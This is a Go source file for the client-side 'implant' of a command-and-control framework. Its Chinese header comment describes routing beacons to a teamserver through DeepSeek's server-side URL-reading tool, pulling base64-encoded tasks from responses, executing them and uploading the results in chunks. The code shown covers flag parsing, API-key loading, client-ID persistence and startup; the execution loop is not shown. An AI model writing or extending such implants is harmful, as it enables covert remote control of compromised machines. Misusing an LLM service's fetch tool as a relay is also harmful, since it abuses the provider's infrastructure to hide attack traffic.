// implant: 客户机侧 agent
//
// 直接 `implant --server https://xxx` 即可上线：自动生成并持久化 cid，
// 通过 DeepSeek 的 deepseek_read_url 服务端工具把 GET beacon 打到 teamserver，
// 从 201 响应正文 BEGIN:<b64(JSON任务)>:END 里领取任务，执行后分片回传结果。
package main

import (
	"flag"
	"fmt"
	"log"
	"net/http"
	"os"
	"time"

	"deepseek-fetch-c2/internal/proto"
)

type Implant struct {
	Server          string
	Key             string
	Model           string
	Interval        float64
	MaxCycles       int
	TimeoutSec      int
	StatePath       string
	RegisterEvery   int
	Parallel        int
	CID             string
	Seq             int
	Queues          []*ChunkQueue
	PendingTask     *proto.Task
	History         map[string]string
	BeaconsSinceReg int
	AttemptCtr      int
	HTTPClient      *http.Client
}

func main() {
	var (
		server        = flag.String("server", "", "teamserver 公网地址(不带 /c2)，如 https://xxx")
		cid           = flag.String("cid", "", "可选，不填自动生成并持久化")
		key           = flag.String("key", "", "DeepSeek API Key(默认读 DEEPSEEK_API_KEY)")
		model         = flag.String("model", "deepseek-flash", "模型名")
		interval      = flag.Float64("interval", 2.0, "空闲轮询间隔(秒)")
		maxCycles     = flag.Int("max-cycles", 0, "最大循环数，0=无限")
		timeout       = flag.Int("timeout", 120, "单条命令执行超时(秒)")
		statePath     = flag.String("state", ".implant_state.json", "本地持久化状态文件")
		registerEvery = flag.Int("register-every", 12, "每多少个 beacon 重发一次主机信息")
		parallel      = flag.Int("parallel", 3, "并发上传分片数(1=串行)")
	)
	flag.Parse()

	if *server == "" {
		log.Fatal("need --server")
	}
	apiKey := *key
	if apiKey == "" {
		apiKey = os.Getenv("DEEPSEEK_API_KEY")
	}
	if apiKey == "" {
		log.Fatal("need DEEPSEEK_API_KEY env or --key")
	}
	if *parallel < 1 {
		*parallel = 1
	}
	im := &Implant{
		Server:        trimSlash(*server),
		Key:           apiKey,
		Model:         *model,
		Interval:      *interval,
		MaxCycles:     *maxCycles,
		TimeoutSec:    *timeout,
		StatePath:     *statePath,
		RegisterEvery: *registerEvery,
		Parallel:      *parallel,
		HTTPClient:    &http.Client{Timeout: 300 * time.Second},
		History:       map[string]string{},
	}
	im.loadState()
	if *cid != "" {
		im.CID = *cid
	}
	if im.CID == "" {
		im.CID = newCID()
	}
	im.saveState()
	fmt.Printf("[*] implant v2-go cid=%s -> %s model=%s interval=%vs parallel=%d\n",
		im.CID, im.Server, im.Model, im.Interval, im.Parallel)
	im.run()
}
